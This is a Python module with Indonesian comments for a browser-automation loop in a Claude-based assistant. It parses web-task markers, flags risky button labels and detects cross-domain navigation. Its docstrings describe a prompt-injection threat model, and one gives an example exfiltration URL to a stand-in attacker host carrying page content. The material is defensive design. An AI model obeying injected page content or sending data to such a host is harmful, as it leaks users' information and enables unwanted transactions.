"""Loop lihat-pikir-tindak untuk otomasi web.

KENAPA DUA LAPIS PENANDA: sesi Claude utama tidak pernah melihat halaman,
jadi menyuruhnya menyebut langkah sama dengan menyuruhnya menebak selector.
Ia hanya menyebut TUJUAN lewat "[WEB ...]". Sesi kedua — yang melihat snapshot
halaman — yang menyebut langkah.

Sesi kedua itu juga tidak tahu apa-apa tentang pengguna: tidak ada vault,
tidak ada nama proyek, tidak ada tool sama sekali. Isi halaman adalah masukan
tak tepercaya yang masuk ke prompt, jadi sesi yang membacanya dibuat sekosong
mungkin — kalau dibajak, yang dibajak adalah sesi yang tidak bisa berbuat
apa-apa dan tidak memegang rahasia apa pun.

Modul ini tidak menyentuh browser sendiri. Yang melakukannya chrome.py, dan
ia disuntikkan dari luar supaya seluruh logika di sini bisa diuji tanpa
browser — pytest tidak menjangkau perilaku Chrome.
"""
from __future__ import annotations

import re
from urllib.parse import urlparse

# Kata yang membuat sebuah klik perlu ditanyakan lebih dulu.
#
# Dicocokkan sebagai POTONGAN, bukan kata utuh — dan itu kebalikan dari aturan
# di permissions.py, dengan sengaja. Di sana kecocokan longgar MEMBEBASKAN
# sesuatu ("ls" ikut membebaskan "lsof"), jadi harus ketat. Di sini kecocokan
# longgar MENAHAN sesuatu, jadi kelewat waspada cuma berarti satu dialog yang
# tidak perlu — sementara kelewat longgar berarti transaksi yang tidak pernah
# ditanyakan.
#
# BATAS REM INI: teks tombol ditulis oleh situsnya sendiri. Situs yang
# memusuhi pengguna bisa menamai tombol transfernya "Lanjut". Rem ini
# menangkap salah dengar dan kecelakaan, bukan situs jahat — lihat spec
# bagian 5.2, dan peringatan soal akun bank di config/lyra.toml.
_KATA_BAHAYA = (
    "bayar", "beli", "checkout", "pesan", "hapus", "kirim", "transfer",
    "konfirmasi", "submit", "langgan",
    "pay", "buy", "order", "delete", "remove", "send", "confirm",
    "purchase", "subscribe",
)


def tombol_berbahaya(label: str) -> bool:
    """Perlukah klik ini ditanyakan lebih dulu ke pengguna?"""
    return any(k in (label or "").lower() for k in _KATA_BAHAYA)


def _domain(url: str) -> str:
    host = (urlparse(url or "").hostname or "").lower()
    return host[4:] if host.startswith("www.") else host


def lintas_domain(sekarang: str, tujuan: str) -> bool:
    """Apakah perpindahan ini keluar dari domain yang sedang dibuka?

    Pengguna menolak daftar putih domain saat brainstorming, jadi ini
    satu-satunya yang menahan data keluar. Halaman yang membajak pengemudi
    bisa mencoba "https://penyerang/?data=<isi halaman>", dan dialognya
    menampilkan alamat lengkap sehingga upaya itu terlihat.

    Subdomain yang berbeda dihitung berbeda, dan alamat tanpa host — file:,
    javascript: — selalu dianggap lintas. Keduanya bertanya lebih sering
    daripada perlu, dan itu arah salah yang benar untuk sebuah rem.
    """
    d_tujuan = _domain(tujuan)
    if not d_tujuan:
        return True
    return _domain(sekarang) != d_tujuan


# "[WEB tujuan]" atau "[WEB https://... | tujuan]"
#
# IGNORECASE dan tidak terikat ^...$, alasannya sama dengan buka.py: penanda
# yang tidak dikenali berarti permintaan pengguna hilang diam-diam, dan
# penanda yang tidak dibuang akan dibacakan keras-keras lewat speaker.
_PENANDA = re.compile(r"\[WEB\b([^\]]*)\]", re.IGNORECASE)


class Ditolak(Exception):
    """Usulan yang tidak boleh, atau tidak bisa, dijalankan."""


def _belah(isi: str) -> tuple[str | None, str]:
    """Pisahkan URL awal dari tujuan.

    Kiri hanya dianggap URL kalau ia benar-benar berskema http(s). Model
    memakai "|" sebagai tanda baca biasa juga, dan memperlakukan setiap "|"
    sebagai pemisah akan memotong tujuannya jadi separuh.
    """
    if "|" in isi:
        kiri, _, kanan = isi.partition("|")
        kiri, kanan = kiri.strip(), kanan.strip()
        if kiri.startswith(("http://", "https://")):
            return kiri, kanan
    return None, isi.strip()


def pisahkan(jawaban: str) -> tuple[str, list[tuple[str | None, str]]]:
    """Pisahkan penanda [WEB ...] dari teks jawaban.

    Bentuknya sengaja meniru buka.pisahkan() baris demi baris, termasuk
    perlakuan terhadap penanda yang muncul di tengah kalimat.

    Membatasi jadi satu tugas per perintah BUKAN tugas fungsi ini — itu
    keputusan main.py. Di sini semuanya harus tetap terlihat supaya yang
    kelebihan bisa dilaporkan, bukan hilang diam-diam.
    """
    baris_bersih: list[str] = []
    tugas: list[tuple[str | None, str]] = []

    for baris in jawaban.splitlines():
        ditemukan: list[tuple[str | None, str]] = []

        def ambil(cocok: re.Match) -> str:
            url, tujuan = _belah(cocok.group(1))
            if tujuan or url:
                ditemukan.append((url, tujuan))
            return ""

        sisa = _PENANDA.sub(ambil, baris)
        tugas.extend(ditemukan)

        if sisa == baris:                 # tidak ada penanda di baris ini
            baris_bersih.append(baris)
        elif sisa.strip():                # masih ada kalimat yang tersisa
            baris_bersih.append(sisa.strip())

    return "\n".join(baris_bersih).strip(), tugas
